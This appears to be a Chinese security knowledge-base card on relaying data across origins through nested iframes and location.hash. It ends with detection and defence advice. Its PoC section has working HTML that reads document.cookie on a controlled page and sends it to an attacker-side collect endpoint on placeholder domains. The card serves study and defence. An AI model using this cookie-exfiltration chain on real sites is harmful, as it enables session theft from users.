---
id: web-generic-iframe-location-hash-cross-origin-data-relay
title: iframe + location.hash 跨域数据中转：受控页把数据拼进攻击者同源代理页 URL 的 fragment，代理页读 location.hash 后经 parent.parent 回传
type: scenario
domain: web
path: web/generic
technique: iframe-location-hash-cross-origin-data-relay
tags:
- web
- location-hash
- url-fragment
- cross-origin
- iframe
- same-origin-policy
- data-exfiltration
- browser
- frontend
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1538
  verified_at: '2026-12-22T16:04:54+08:00'
  notes: 已对照原文核对：嵌套 iframe + proxy.html hash + parent.parent 回传的结构同原文第 2 节文字描述一致；原文代码位于未下载截图中，PoC 已注明按文字还原；dedup 与相邻卡边界成立；未执行 PoC
url: /docs/web/generic/web-generic-iframe-location-hash-cross-origin-data-relay/
draft: false
kb_aliases:
- location.hash 跨域传递
- hash 跨域数据中转
- iframe hash 传递数据
- fragment 跨域回传
- location.hash 跨域读取
- proxy.html hash 传递
- URL fragment 跨域数据通道
---

## 一句话结论

URL fragment（`location.hash`）不会随请求发给服务器，却能被加载该 URL 的页面用同源脚本通过 `location.hash` 读出；当攻击者能控制目标源 B 的页面内容时，B 页把数据拼进指向 A 源代理页的 iframe 地址（`proxy.html#<data>`），A 源代理页读取自己的 `location.hash`，再经 `parent.parent` 跨过中间层把数据交给 A 源主页——数据因此从 B 源跨越源边界回到 A 源，且不产生携带数据的网络请求。

## 原理

- 同源策略阻止 A 源脚本读取 B 源的 DOM/响应，但 A 源页面读取**自己**文档 URL 的 fragment 不受任何跨源限制；fragment 由浏览器在本地解析，也不会发给服务器。
- 原文的嵌套结构：A 源主页 iframe 加载 B 源的 data 页；B 源的 data 页再 iframe 加载 A 源的 `proxy.html`，并把数据放进 `proxy.html` 的 hash（`proxy.html#<data>`）。`proxy.html` 与 A 源主页同源，读自己的 `location.hash` 即得数据；它处在「proxy → B data → A 主页」两层父窗口之内，`parent.parent` 正好指向 A 源主页，同源可直接访问，把 hash 数据交出去。
- 为什么跨源的那一跳能成立：B 页（可控内容）只是**设置**另一个 iframe 的 URL（含 fragment），不需要读取 A 源任何东西；设置 URL 不受同源策略限制。真正读取 fragment 的是 A 源自己的 `proxy.html`，属于同源读取。
- 与 window.name 通道的区别：数据由 B 页主动写进 A 源页面的 URL，不依赖 iframe 导航到同源页后的属性保留；代价是数据要能编码进 URL，且长度受限。
- 原文采用的是嵌套 iframe + `parent.parent` 的结构；简化变体（本卡补充，原文未展开）：B 的 data 页直接把自己导航到 `http://a.test.com/proxy.html#<data>`（同一 iframe 内跳转），A 的 proxy 页读取 hash 后即可回传。
- 边界：B 页需允许被 A 页 iframe 嵌入（无 `X-Frame-Options` / `CSP frame-ancestors` 限制）；A 的 `proxy.html` 需允许被 B 页 iframe 嵌入（攻击者自控，通常无限制）；数据量受 URL 长度限制，过大需分片；现代浏览器的 `Referer` 策略不影响 fragment 读取。

## 触发条件

- 攻击者能控制目标源 B 上的页面内容（如上传 HTML、存储型 HTML 注入等），能在 B 页内把数据写入指向 A 源页面的 URL fragment；
- 该 B 页面允许被攻击者页面 iframe 嵌入（无 `X-Frame-Options` / `CSP frame-ancestors` 限制）；
- A 源提供一个与攻击者主页同源的代理页（`proxy.html`），能读取自身 `location.hash` 并回传给主页（`parent.parent`、`postMessage` 或直接改同源父页属性均可）；
- 待回传数据能编码进 URL fragment（或分片）。

## 利用步骤

1. A 源主页（`getB_byhash.html`）用 iframe 加载 B 源的 data 页，并在主页上准备接收函数（如 `recv(data)`）。
2. B 源 data 页（可控内容）用 iframe 加载 A 源 `proxy.html`，URL 形如 `http://a.test.com/proxy.html#<编码后的数据>`。
3. `proxy.html` 与 A 源主页同源，读取 `location.hash` 得到数据。
4. `proxy.html` 通过 `parent.parent`（跨过 B 的 data 页这一层父窗口）访问 A 源主页，把数据交给它（如 `parent.parent.recv(...)`）。
5. A 源主页把数据外带到收集端。

## PoC

A 源主页：

```html
<!-- http://a.test.com/getB_byhash.html -->
<iframe src="http://b.test.com/data.html"></iframe>
<script>
  function recv(data) {
    new Image().src = 'http://a.test.com/collect?d=' + encodeURIComponent(data);
  }
</script>
```

B 源 data 页（可控内容）：

```html
<!-- http://b.test.com/data.html -->
<script>
  var data = document.cookie;   // 或 B 源同源接口返回的数据
  document.write(
    '<iframe src="http://a.test.com/proxy.html#' + encodeURIComponent(data) + '"></iframe>'
  );
</script>
```

A 源代理页：

```html
<!-- http://a.test.com/proxy.html -->
<script>
  // proxy 与 A 源主页同源；parent 是 B 源 data 页（跨源），parent.parent 是 A 源主页
  var data = decodeURIComponent(location.hash.slice(1));
  parent.parent.recv(data);
</script>
```

说明：仅用于授权测试；示例域名均为占位。原文的完整代码在截图中（kb next 未下载到本地），本 PoC 按原文文字描述的结构还原。

## 变体与关联

- 同篇的另一种跨源回传通道：window.name 跨域传递 [[web-generic-window-name-cross-origin-data-transfer]]
- 同父域子站把 document.domain 放宽到公共父域后互读 [[web-generic-xss-document-domain-relaxation-subdomain-xss-escalation]]
- 简化变体：B 页直接 `location = 'http://a.test.com/proxy.html#' + data`，省去第二层 iframe 与 `parent.parent`
- 用 `postMessage` 代替 `parent.parent` 回传（proxy 与主页同源，可直接调用或 `postMessage`）
- 其他跨源数据读取面：JSONP 劫持 [[web-generic-jsonp-hijack-script-credential-read-token-theft]]、XSSI [[web-generic-xssi-dynamic-js-sensitive-data-prototype-hook]]、CORS 通配 [[web-generic-cors-wildcard-star-anonymous-read]]
- fragment 被页面脚本当作攻击者输入源的相反方向（客户端 CSRF）[[web-generic-csrf-client-side-js-input-forge-request]]

## 检测与防御

- 防御：敏感页面禁止被 iframe 嵌入（`X-Frame-Options: DENY` 或 `CSP frame-ancestors 'none'`）；用户可控 HTML 放到独立源；不要把敏感数据经 URL fragment 传递或写入 `location.hash`；前端对 `location.hash` 的敏感使用做白名单校验。
- 检测：B 源页面出现指向外部域且 fragment 含长编码串的 iframe；页面间通过 `location.hash` 传递长字符串的行为；异常 Referer 的跨源 iframe 加载。
- 修复思路：根因是「可控内容与敏感数据同源」，应从上传/HTML 注入入口收敛。
